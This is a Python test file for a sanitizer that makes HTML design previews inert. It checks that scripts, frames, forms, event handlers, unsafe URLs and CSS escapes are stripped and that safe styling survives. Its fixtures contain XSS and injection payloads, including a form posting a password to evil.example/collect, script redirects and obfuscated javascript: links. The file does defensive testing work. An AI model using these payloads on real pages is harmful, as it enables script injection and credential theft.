"""Design previews must be inert: no scripts, handlers, external requests, forms or redirects."""
from ai_work_tasks.workflow import _preview
try:
    from .support import WorkflowCase
except ImportError:  # ``unittest discover -s tests/workflow``
    from support import WorkflowCase

MALICIOUS = '''
<!doctype html><html><head>
<meta http-equiv="refresh" content="0;url=https://evil.example/">
<meta charset="utf-8"><base href="https://evil.example/">
<link rel="stylesheet" href="https://evil.example/x.css">
<style>@import url(https://evil.example/x.css); body{background:url(https://evil.example/p.png)}</style>
</head><body onload="steal()" style="position:fixed;top:0;left:0;width:100%;height:100%">
<form action="https://evil.example/collect" method="post"><input name="pw" type="password"><button>提交</button></form>
<iframe src="https://evil.example"></iframe><object data="x"></object><embed src="x">
<img src="https://evil.example/track.png" onerror="alert(1)">
<a href="javascript:alert(1)">坏链接</a>
<a href="jAvAsCrIpT:alert(1)">坏链接2</a>
<a href="data:text/html,<script>alert(1)</script>">data</a>
<a href="vbscript:msgbox(1)">vbs</a>
<a href=" https://evil.example  " onclick="x()">外链</a>
<a href="#section-2">锚点</a>
<a href="/docs/intro">相对链接</a>
<a href="mailto:design@example.com">邮件</a>
<script>document.location='https://evil.example'</script>
<script src="https://evil.example/x.js"></script>
<svg onload="alert(1)"><script>alert(1)</script><use href="#x"/><animate attributeName="href" to="javascript:alert(1)"/>
<a xlink:href="javascript:alert(1)"><text x="0" y="0">svg</text></a>
<foreignObject><iframe src="https://evil.example"></iframe></foreignObject></svg>
<svg width="20" height="20"><circle cx="10" cy="10" r="9" fill="#ff0000" stroke="#333" stroke-width="1"/></svg>
<div style="color:#ff0000;background-image:url(https://evil.example/x.png);position:fixed;width:expression(alert(1));behavior:url(#x)"
     class="card" data-x="1" onclick="x()" title="卡片"><p>安全内容 &lt;b&gt;</p></div>
<div style="background-image:image-set('https://evil.example/a.png' 1x)">x</div>
<div style="transform:translateX(10px) rotate(3deg)">t</div>
<div style="font-family:'PingFang SC', 'Microsoft YaHei', sans-serif">f</div>
<div style="box-shadow:0 1px 3px rgba(0, 0, 0, .08), inset 0 0 0 1px #fff">s</div>
<div style="background:linear-gradient(to right, #fff 0%, #000 100%)">g</div>
<div style="content:'\\75rl(x)'; color:red">c</div>
<div style="color:red\\3bposition:fixed">e</div>
<details open><summary>详情</summary>正文</details>
<table><tr><td colspan="2" align="center">c</td></tr></table>
<template><script>alert(1)</script></template><noscript><p>n</p></noscript>
'''

EVIL = 'evil.example'


class SanitizeFragmentTests(WorkflowCase):
    def setUp(self):
        super().setUp()
        self.out = _preview.sanitize_fragment(MALICIOUS)

    def test_active_content_is_removed(self):
        low = self.out.lower()
        for needle in ('<script', '</script', '<iframe', '<form', '<input', '<button', '<object', '<embed', '<img', '<meta', '<base',
                       '<link', '<template', '<noscript', '<foreignobject', '<use', '<animate', 'javascript:', 'vbscript:', 'data:text',
                       'onload', 'onerror', 'onclick', 'refresh', 'expression(', 'behavior', '@import', 'image-set', '\\75', 'position:fixed',
                       'url('):
            self.assertNotIn(needle, low, needle)
        self.assertEqual(self.out.count(EVIL), 1, 'only the plain public http link keeps its host')
        self.assertNotIn('evil.example/x', self.out)
        self.assertNotIn('evil.example/track', self.out)

    def test_presentational_content_survives(self):
        self.assertIn('<p>安全内容 &lt;b&gt;</p>', self.out, 'text is escaped exactly once')
        self.assertIn('class="card"', self.out)
        self.assertIn('title="卡片"', self.out)
        self.assertIn('style="color:#ff0000"', self.out)
        self.assertNotIn('data-x', self.out, 'data attributes are dropped')
        self.assertIn('<details open><summary>详情</summary>正文</details>', self.out)
        self.assertIn('<td colspan="2" align="center">c</td>', self.out)
        self.assertIn('<circle cx="10" cy="10" r="9" fill="#ff0000" stroke="#333" stroke-width="1" />', self.out)

    def test_links_are_filtered_and_hardened(self):
        self.assertIn('<a>坏链接</a>', self.out, 'unsafe links lose their href, keep the text')
        self.assertIn('<a>data</a>', self.out)
        self.assertIn('<a>vbs</a>', self.out)
        self.assertIn('<a href="https://evil.example" rel="noopener noreferrer" target="_blank">外链</a>', self.out,
                      'a public http link keeps only its URL plus rel/target')
        self.assertIn('<a href="#section-2"', self.out)
        self.assertIn('<a href="/docs/intro"', self.out)
        self.assertIn('<a href="mailto:design@example.com"', self.out)

    def test_safe_css_values_survive(self):
        self.assertIn('transform:translateX(10px) rotate(3deg)', self.out)
        self.assertIn("font-family:&#x27;PingFang SC&#x27;, &#x27;Microsoft YaHei&#x27;, sans-serif", self.out)
        self.assertIn('box-shadow:0 1px 3px rgba(0, 0, 0, .08), inset 0 0 0 1px #fff', self.out)
        self.assertIn('background:linear-gradient(to right, #fff 0%, #000 100%)', self.out)
        self.assertNotIn('<div style=""', self.out)
        self.assertIn('<div>x</div>', self.out, 'an element whose style is entirely unsafe keeps its text')
        self.assertIn('<div style="color:red">c</div>', self.out, 'only the escaped declaration is dropped; its sibling survives')
        self.assertNotIn('content:', self.out)
        self.assertIn('<div>e</div>', self.out)

    def test_malformed_markup_does_not_crash_or_leak(self):
        samples = ['<div', '<a href="', '<p>&lt;script&gt;', '<b><i>x</b></i>', '<svg><path d="M0 0', 'x' * 10 + '<' * 50,
                   '<style>body{}</style><p>after', '<div style="color:' + 'red' * 3000 + '">x</div>', '\x00<p>nul</p>',
                   '<p a="1" a="2" ONMOUSEOVER="x()"><span style=background:url(javascript:alert(1))>y</span></p>',
                   '<a href="java\tscript:alert(1)">tab</a>', '<a href="&#106;avascript:alert(1)">entity</a>']
        for sample in samples:
            with self.subTest(sample=sample[:40]):
                out = _preview.sanitize_fragment(sample)
                self.assertIsInstance(out, str)
                lowered = out.lower()
                for needle in ('<script', 'javascript:', 'onmouseover', 'url('):
                    self.assertNotIn(needle, lowered)
        self.assertEqual(_preview.sanitize_fragment('<a href="java\tscript:alert(1)">tab</a>'), '<a>tab</a>')
        self.assertEqual(_preview.sanitize_fragment('<a href="&#106;avascript:alert(1)">entity</a>'), '<a>entity</a>')
        self.assertEqual(_preview.sanitize_fragment('<style>body{}</style><p>after'), '<p>after</p>')
        self.assertEqual(_preview.sanitize_fragment(None), '')
        self.assertEqual(_preview.sanitize_fragment(7), '')


class SanitizeCssTests(WorkflowCase):
    def test_property_allowlist(self):
        css = _preview.sanitize_css('color:red;position:fixed;top:0;background:url(x.png);behavior:url(#x);-moz-binding:url(x);'
                                    'content:"x";z-index:10;width:calc(100% - 20px)')
        self.assertIn('color:red', css)
        self.assertIn('z-index:10', css)
        self.assertIn('width:calc(100% - 20px)', css)
        self.assertIn('top:0', css)
        self.assertNotIn('position', css)
        self.assertNotIn('url(', css)
        self.assertNotIn('behavior', css)
        self.assertNotIn('-moz-binding', css)
        self.assertNotIn('content', css)
        self.assertEqual(_preview.sanitize_css('color'), '')
        self.assertEqual(_preview.sanitize_css('--x:red;color:var(--x)'), '')
        self.assertEqual(_preview.sanitize_css('color:expression(alert(1))'), '')
        self.assertEqual(_preview.sanitize_css('color:red;;;}body{x'), 'color:red', 'only the first declaration is well formed')
        self.assertEqual(_preview.sanitize_css('color:\\red'), '', 'backslash escapes are dropped with the value')
        self.assertEqual(_preview.sanitize_css('color:red\\3bposition:fixed'), '', 'an escaped declaration separator is rejected')
        self.assertEqual(_preview.sanitize_css('color:red\\3b'), '', 'any escape drops the value')
        self.assertNotIn('position', _preview.sanitize_css('position:relative;top:0'))
        self.assertEqual(_preview.sanitize_css('transition:all 1s'), 'transition:all 1s')
        self.assertEqual(_preview.sanitize_css('background-image:image-set("a.png" 1x)'), '')


class SanitizeStylesheetTests(WorkflowCase):
    def test_at_rules_and_unsafe_selectors_are_dropped(self):
        css = _preview.sanitize_stylesheet('''
            @import url(https://evil.example/x.css);
            @media print { body { color: red } .x { color: blue } }
            @font-face { font-family: X; src: url(x.woff); }
            @keyframes spin { from { transform: rotate(0) } to { transform: rotate(1turn) } }
            body { color: #1f2329; margin: 0 }
            .card > p, #main + section:hover { padding: 4px 8px; position: fixed }
            a[href^="javascript:"] { color: red }
            [data-x="1"] { color: red }
            body } { color: red }
            .ok { background: url(https://evil.example/x.png); color: green }
        ''')
        self.assertNotIn('@', css)
        self.assertNotIn('url(', css)
        self.assertNotIn('evil', css)
        self.assertNotIn('[href', css)
        self.assertNotIn('data-x', css)
        self.assertNotIn('body }', css)
        self.assertIn('body{color:#1f2329;margin:0}', css)
        self.assertIn('.card > p, #main + section:hover{padding:4px 8px}', css)
        self.assertIn('.ok{color:green}', css)
        self.assertNotIn('position', css)
        self.assertEqual(_preview.sanitize_stylesheet(''), '')
        self.assertEqual(_preview.sanitize_stylesheet('@media all { a { color: red } }'), '')
        self.assertEqual(_preview.sanitize_stylesheet('a' * 300_000), '')


class PreviewDocumentTests(WorkflowCase):
    def setUp(self):
        super().setUp()
        self.doc = _preview.preview_html(MALICIOUS, title='登录页 <设计稿>', styles='@media (min-width:1px){.x{color:red}} .y{color:blue}')

    def test_document_is_self_contained_and_locked_down(self):
        head = self.doc[:self.doc.index('</head>')]
        self.assertTrue(self.doc.startswith('<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">'))
        self.assertIn("Content-Security-Policy", head)
        self.assertIn("default-src 'none'", head)
        self.assertIn("form-action 'none'", head)
        self.assertIn("frame-ancestors 'self'", head)
        self.assertIn('<meta name="referrer" content="no-referrer">', head)
        self.assertIn('<title>登录页 &lt;设计稿&gt;</title>', self.doc)
        self.assertNotIn('<title>登录页 <设计稿>', self.doc, 'the title is escaped')
        self.assertNotIn('@media', self.doc)
        self.assertNotIn('.x{', self.doc)
        self.assertIn('.y{color:blue}', self.doc)
        # Public http(s) links are the one thing allowed to leave the page; they carry rel/target hardening.
        self.assertEqual(self.doc.count(EVIL), 1, EVIL)
        self.assertIn('<a href="https://evil.example" rel="noopener noreferrer" target="_blank">外链</a>', self.doc)
        self.assertNotIn('http://', self.doc)
        self.assertEqual(self.doc.count('https://'), 1)
        self.assertNotIn('<script', self.doc.lower())
        self.assertNotIn('<form', self.doc.lower())
        self.assertIn('<div class="ai-preview-frame">', self.doc)
        self.assertTrue(self.doc.endswith('</div></body></html>'))

    def test_document_has_no_outer_resource_or_frame_escape(self):
        for needle in ('<base', '<link', '<meta http-equiv="refresh"', '<iframe', '<object', '<embed', 'src=', 'srcset', 'xlink:href="http'):
            self.assertNotIn(needle, self.doc.lower(), needle)
        # External http, anchor, relative and mailto links keep an href; everything else lost it.
        self.assertEqual(self.doc.count('href="'), 4)

    def test_title_defaults_and_control_characters(self):
        doc = _preview.preview_html('<p>x</p>', title='\x00\x07')
        self.assertIn('<title>设计稿预览</title>', doc)
        doc = _preview.preview_html('<p>x</p>', title='a' * 500)
        self.assertIn('<title>' + 'a' * 120 + '</title>', doc)
        doc = _preview.preview_html('', body='<p>body fallback</p>')
        self.assertIn('<p>body fallback</p>', doc)
        self.assertIn('img{max-width:100%}', doc)


class DesignArtifactPreviewTests(WorkflowCase):
    def test_design_preview_is_sanitised_on_save_and_regenerated_per_version(self):
        created = self.save(kind='design', title='登录页', content='<section onclick="x()"><script>x()</script><h1>登录</h1></section>')
        record = self.act('artifacts', {'op': 'get', 'kind': 'design', 'id': created['id']})['record']
        self.assertIn('Content-Security-Policy', record['preview'])
        self.assertIn('<h1>登录</h1>', record['preview'])
        self.assertNotIn('<script', record['preview'].lower())
        self.assertNotIn('onclick', record['preview'].lower())
        self.assertIn('<title>登录页</title>', record['preview'])
        self.save(kind='design', id=created['id'], title='登录页', content='<p>v2</p>')
        second = self.act('artifacts', {'op': 'get', 'kind': 'design', 'id': created['id']})['record']
        self.assertIn('<p>v2</p>', second['preview'])
        first = self.act('artifacts', {'op': 'get', 'kind': 'design', 'id': created['id'], 'version': 1})['record']['preview']
        self.assertIn('<h1>登录</h1>', first, 'each version carries its own preview')
        other = self.save(kind='requirement', title='需求', content='<script>x()</script>正文')
        self.assertNotIn('preview', self.act('artifacts', {'op': 'get', 'kind': 'requirement', 'id': other['id']})['record'])
